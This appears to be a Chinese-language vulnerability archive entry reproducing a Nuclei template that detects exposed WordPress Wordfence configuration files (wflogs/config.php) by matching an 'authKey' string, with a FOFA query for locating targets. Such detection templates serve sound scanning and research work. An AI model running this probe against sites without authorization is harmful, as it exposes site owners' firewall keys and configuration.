---
title: 'wordfence-config-disclosure: WordPress Wordfence - Configuration File Disclosure'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Wordfence
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordfence-config-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/a-69QbtFUAYP6P3CeDFqOFPhLf9QRQkeaf2iTG7inJllGy-3JEzfATpE4V0PxoXmG0elwd8XdwRVdT49Eizu8uiXdh3uMsfLpcKpKQ5V10eyignPLmo
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wordfence-configuration-file-disclosure_28448
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordfence-config-disclosure.yaml
- https://s4e.io/tools/wordpress-wordfence-waf-logs-and-data-disclosure-detection-scanner
- https://www.nmmapper.com/st/exploitdetails/48061/42367/wordpress-plugin-wordfence745-local-file-disclosure/
- https://cve.imfht.com/poc_detail/ca829c6e97323395b8ef9aeb1b107f3b5d7cd06f
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
---

# wordfence-config-disclosure: WordPress Wordfence - Configuration File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/a-69QbtFUAYP6P3CeDFqOFPhLf9QRQkeaf2iTG7inJllGy-3JEzfATpE4V0PxoXmG0elwd8XdwRVdT49Eizu8uiXdh3uMsfLpcKpKQ5V10eyignPLmo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Wordfence
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The Wordfence Security plugin for WordPress stores configuration files in the /wp-content/wflogs/ directory. These files may be accessible without authentication and can expose sensitive configuration data, firewall rules, attack logs, and internal paths.

## PoC

```yaml
id: wordfence-config-disclosure

info:
  name: WordPress Wordfence - Configuration File Disclosure
  author: ritikchaddha
  severity: medium
  description: |
    The Wordfence Security plugin for WordPress stores configuration files in the /wp-content/wflogs/ directory. These files may be accessible without authentication and can expose sensitive configuration data, firewall rules, attack logs, and internal paths.
  reference:
    - https://wordpress.org/support/topic/files-created-in-wflogs-before-plugin-activated/
    - https://forum.ait-pro.com/forums/topic/wordfence-firewall-wp-contentwflogsconfig-php-file-quarantined/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200
  metadata:
    max-request: 2
    verified: true
    fofa-query: body="/plugins/wordfence"
  tags: wordpress,wp,wp-plugin,wordfence,config,exposure,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    redirects: true
    matchers:
      - type: word
        part: body
        words:
          - "plugins/wordfence"
        internal: true

  - method: GET
    path:
      - "{{BaseURL}}/wp-content/wflogs/config.php"
      - "{{BaseURL}}/wp-content/wflogs/config-synced.php"

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'authKey"'
          - '{s'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402207f85ff206f21e54de61b5644b5e2dc8586ba5a03251879331f503f336064d397022021b99e896403b0c6c81973eeefaf3ca8ad2074c74981ccb3cea04d79fedb4a1a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordfence-config-disclosure-wordpress-wordfence-configuration-file-disclosure.yaml`](../../pocs/2026/2026_wordfence-config-disclosure-wordpress-wordfence-configuration-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordfence-config-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wordfence-configuration-file-disclosure_28448
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordfence-config-disclosure.yaml
- https://s4e.io/tools/wordpress-wordfence-waf-logs-and-data-disclosure-detection-scanner
- https://www.nmmapper.com/st/exploitdetails/48061/42367/wordpress-plugin-wordfence745-local-file-disclosure/
- https://cve.imfht.com/poc_detail/ca829c6e97323395b8ef9aeb1b107f3b5d7cd06f
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
